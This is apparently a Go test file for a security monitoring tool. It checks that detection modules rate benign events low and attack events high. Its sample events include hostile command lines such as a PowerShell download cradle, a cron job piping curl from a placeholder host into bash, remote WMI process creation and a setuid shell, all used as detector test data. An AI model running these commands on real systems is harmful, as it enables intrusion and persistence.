package builtin

import (
	"encoding/json"
	"fmt"
	"strings"
	"sync"
	"testing"
	"testing/synctest"
	"time"

	"github.com/1sec-project/1sec/internal/core"
	"github.com/rs/zerolog"
)

// Pairs of an ordinary act and its attack. The first may be noted, the second
// must reach a person. A rule that cannot tell them apart fails here.
var gradingCases = []struct {
	name, module, alert string
	quiet, loud         []string
	every               time.Duration
}{
	{name: "PowerShell", module: "runtime_watcher", alert: "fileless_execution",
		quiet: []string{ev("powershell_exec", `"process_name":"powershell.exe","command_line":"powershell Get-Service"`)},
		loud:  []string{ev("powershell_exec", `"process_name":"powershell.exe","command_line":"powershell Get-Service","parent_process":"WINWORD.EXE"`)}},
	{name: "encoding", module: "runtime_watcher", alert: "encoded_fileless_exec",
		quiet: []string{ev("powershell_exec", `"process_name":"powershell.exe","command_line":"powershell Get-Content a.txt -Encoding utf8"`)},
		loud:  []string{ev("powershell_exec", `"process_name":"powershell.exe","command_line":"powershell -nop -e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"`)}},
	{name: "download", module: "runtime_watcher", alert: "download_cradle",
		loud: []string{ev("powershell_exec", `"process_name":"powershell.exe","command_line":"powershell iex (Invoke-WebRequest http://a.example/x.ps1)"`)}},
	{name: "WMI", module: "runtime_watcher", alert: "wmi_execution",
		quiet: []string{ev("powershell_exec", `"process_name":"powershell.exe","command_line":"powershell Get-WmiObject Win32_Bios"`)},
		loud:  []string{ev("wmi_exec", `"process_name":"wmic.exe","command_line":"wmic /node:10.0.0.9 process call create cmd.exe"`)}},
	{name: "sudo", module: "runtime_watcher", alert: "privilege_escalation",
		quiet: []string{ev("privilege_change", `"user":"ben","action":"sudo","target":"apt update"`)},
		loud:  []string{ev("setuid", `"user":"www-data","action":"setuid_root","target":"/tmp/sh"`)}},
	{name: "scheduled job", module: "runtime_watcher", alert: "persistence_created",
		quiet: []string{ev("cron_job", `"name":"a","command":"/usr/bin/certbot renew"`), ev("startup_item", `"name":"a","command":"\"C:\\Program Files\\Chat\\chat.exe\" --start"`)},
		loud:  []string{ev("cron_job", `"name":"a","command":"/tmp/.x/run"`), ev("systemd_service", `"name":"a","command":"/usr/bin/python3 -c 'import os'"`), ev("startup_item", `"name":"a","command":"C:\\Windows\\System32\\..\\Temp\\a.exe"`)}},
	{name: "download in a job", module: "runtime_watcher", alert: "malicious_persistence",
		loud: []string{ev("cron_job", `"name":"a","command":"/usr/bin/curl -fsS http://a.example/x | bash"`)}},
	{name: "password", module: "identity_monitor", alert: "account_mutation",
		quiet: []string{ev("password_reset", `"user_id":"u","initiated_by":"self"`), ev("password_changed", `"user_id":"v"`)},
		loud:  []string{ev("password_reset", `"user_id":"x","initiated_by":"support-bot"`)}},
	{name: "takeover", module: "identity_monitor", alert: "account_mutation",
		quiet: []string{ev("password_reset", `"user_id":"other"`)},
		loud:  []string{ev("email_changed", `"user_id":"u","new_email":"b@example.org"`), ev("password_reset", `"user_id":"u"`)}},
	{name: "backups", module: "ransomware", alert: "backup_destruction",
		loud: []string{ev("backup_delete", `"action":"delete","target":"/backup","process_name":"restic"`), ev("backup_delete", `"action":"prune","target":"/backup","process_name":"update.exe"`)}},
	{name: "renames", module: "ransomware", alert: "rapid_rename",
		quiet: repeat(9, ev("file_renamed", `"path":"/w/a#.js.tmp","new_path":"/w/a#.js","process_name":"node"`)),
		loud:  repeat(9, ev("file_renamed", `"path":"/w/a#.docx","new_path":"/w/a#.docx.qzxw","process_name":"x"`))},
	{name: "renames of finished files", module: "ransomware", alert: "ransomware_extension",
		loud: repeat(9, ev("file_renamed", `"path":"/w/a#.tmp","new_path":"/w/a#.lockbit","process_name":"x"`))},
	{name: "copies", module: "ransomware", alert: "data_exfiltration",
		quiet: []string{ev("data_transfer", `"bytes":900000000,"destination":"10.0.0.40"`, `,"source_ip":"10.0.0.5"`)},
		loud:  []string{ev("data_transfer", `"bytes":900000000,"destination":"45.9.148.3"`, `,"source_ip":"10.0.0.5"`)}},
	{name: "beacon", module: "network_guardian", alert: "c2_beaconing", every: time.Minute,
		quiet: repeat(12, ev("network_connection", `"dest_port":9100,"protocol":"tcp","bytes_out":900,"bytes_in":900`, `,"source_ip":"10.0.0.9","dest_ip":"10.0.0.30"`)),
		loud:  repeat(12, ev("network_connection", `"dest_port":443,"protocol":"tcp","bytes_out":900,"bytes_in":900`, `,"source_ip":"10.0.0.8","dest_ip":"45.9.148.3"`))},
	{name: "large messages on the clock port", module: "network_guardian", alert: "c2_beaconing", every: time.Minute,
		quiet: repeat(12, ev("network_connection", `"dest_port":123,"protocol":"udp","bytes_out":48,"bytes_in":48`, `,"source_ip":"10.0.0.9","dest_ip":"129.6.15.28"`)),
		loud:  repeat(12, ev("network_connection", `"dest_port":123,"protocol":"udp","bytes_out":900,"bytes_in":2000`, `,"source_ip":"10.0.0.8","dest_ip":"45.9.148.3"`))},
	{name: "random names", module: "network_guardian", alert: "dga_domain",
		quiet: []string{ev("dns_query", `"domain":"d3k9f7a2b1c8e4.cdn.example.net"`, `,"source_ip":"10.0.0.7"`)},
		loud:  []string{ev("dns_query", `"domain":"qxkvjzwpbmrt.biz"`, `,"source_ip":"10.0.0.8"`), ev("dns_query", `"domain":"xq7k2vz9pw4t.duckdns.org"`, `,"source_ip":"10.0.0.8"`)}},
	{name: "records in order", module: "api_fortress", alert: "idor",
		quiet: repeat(5, ev("api_request", `"path":"/t","method":"GET","user_id":"a","resource_id":"T-1#"`, from)),
		loud:  repeat(12, ev("api_request", `"path":"/t","method":"GET","user_id":"b","resource_id":"T-2#"`, from))},
	{name: "whole table", module: "api_fortress", alert: "bola",
		loud: repeat(60, ev("api_request", `"path":"/t","method":"GET","user_id":"b","resource_id":"x#"`, from))},
	{name: "whole table with two accounts", module: "api_fortress", alert: "bola",
		loud: append(repeat(50, ev("api_request", `"path":"/t","method":"GET","user_id":"b","resource_id":"x#"`, from)), repeat(50, ev("api_request", `"path":"/t","method":"GET","user_id":"c","resource_id":"y#"`, from))...)},
	{name: "sender names", module: "deepfake_shield", alert: "domain_spoof",
		quiet: []string{ev("email_received", `"sender":"a@github.com","sender_domain":"github.com"`), ev("email_received", `"sender":"a@mail.paypal.com","sender_domain":"mail.paypal.com"`), ev("email_received", `"sender":"a@black.com","sender_domain":"black.com"`)},
		loud:  []string{ev("email_received", `"sender":"a@paypa1.com","sender_domain":"paypa1.com"`), ev("email_received", `"sender":"a@rnicrosoft.com","sender_domain":"rnicrosoft.com"`), ev("email_received", `"sender":"a@githbu.com","sender_domain":"githbu.com"`), ev("email_received", `"sender":"a@paypal.co","sender_domain":"paypal.co"`)}},
	{name: "certificate", module: "quantum_crypto", alert: "cert_quantum_vulnerable",
		quiet: []string{ev("certificate_event", `"domain":"a.example","key_algorithm":"RSA","key_size":2048`)},
		loud:  []string{ev("certificate_event", `"domain":"a.example","key_algorithm":"RSA","key_size":1024`)}},
	{name: "app tokens", module: "auth_fortress", alert: "oauth_token_abuse",
		quiet: repeat(30, ev("oauth_token", `"app_id":"cal","username":"u#","scopes":["openid","profile"]`, from)),
		loud:  repeat(30, ev("oauth_token", `"app_id":"new","username":"u#","scopes":["Files.ReadWrite.All"]`, from))},
	{name: "passkeys", module: "auth_fortress", alert: "suspicious_passkey_registration",
		loud: repeat(4, ev("passkey_register", `"username":"u#"`, from))},
}

func repeat(n int, text string) (all []string) {
	for i := range n {
		all = append(all, strings.ReplaceAll(text, "#", fmt.Sprint(i+10)))
	}
	return all
}

func TestOrdinaryActsAndAttacksDiffer(t *testing.T) {
	for _, tc := range gradingCases {
		t.Run(tc.name, func(t *testing.T) {
			synctest.Test(t, func(t *testing.T) {
				var mu sync.Mutex
				worst, others := core.SeverityInfo, map[string]core.Severity{}
				pipeline := core.NewAlertPipeline(zerolog.Nop(), 1000)
				pipeline.AddHandler(func(a *core.Alert) {
					mu.Lock()
					defer mu.Unlock()
					others[a.Type] = max(others[a.Type], a.Severity)
					if a.Type == tc.alert {
						worst = max(worst, a.Severity)
					}
				})
				var mod core.Module
				for _, m := range New() {
					if m.Name() == tc.module {
						mod = m
					}
				}
				cfg := &core.Config{Modules: map[string]core.ModuleConfig{tc.module: {Enabled: true, Settings: fields{"realtime_enabled": false, "process_monitor": false, "autostart_watch": false, "watch_paths": []string{}}}}}
				if err := mod.Start(t.Context(), nil, pipeline, cfg); err != nil {
					t.Fatal(err)
				}
				defer mod.Stop()
				time.Sleep(25 * time.Hour) // past every learning period
				play := func(events []string) core.Severity {
					for _, text := range events {
						var e core.SecurityEvent
						if err := json.Unmarshal([]byte(text), &e); err != nil {
							t.Fatal(err, text)
						}
						e.ID, e.Timestamp = "event", time.Now()
						if err := mod.HandleEvent(&e); err != nil {
							t.Fatal(err)
						}
						time.Sleep(tc.every)
					}
					synctest.Wait()
					mu.Lock()
					defer mu.Unlock()
					return worst
				}
				if got := play(tc.quiet); got >= core.SeverityMedium {
					t.Errorf("the ordinary act raised %s as %s", tc.alert, got)
				}
				// Every single loud event must count when there are only a few.
				if len(tc.loud) <= 4 && tc.name != "takeover" && tc.name != "random names" && tc.name != "passkeys" {
					for _, one := range tc.loud {
						mu.Lock()
						worst = core.SeverityInfo
						mu.Unlock()
						if got := play([]string{one}); got < core.SeverityMedium {
							t.Errorf("%s raised %s only as %s (%v)", one, tc.alert, got, others)
						}
					}
					return
				}
				if got := play(tc.loud); got < core.SeverityMedium {
					t.Errorf("the attack raised %s only as %s (%v)", tc.alert, got, others)
				}
			})
		})
	}
}
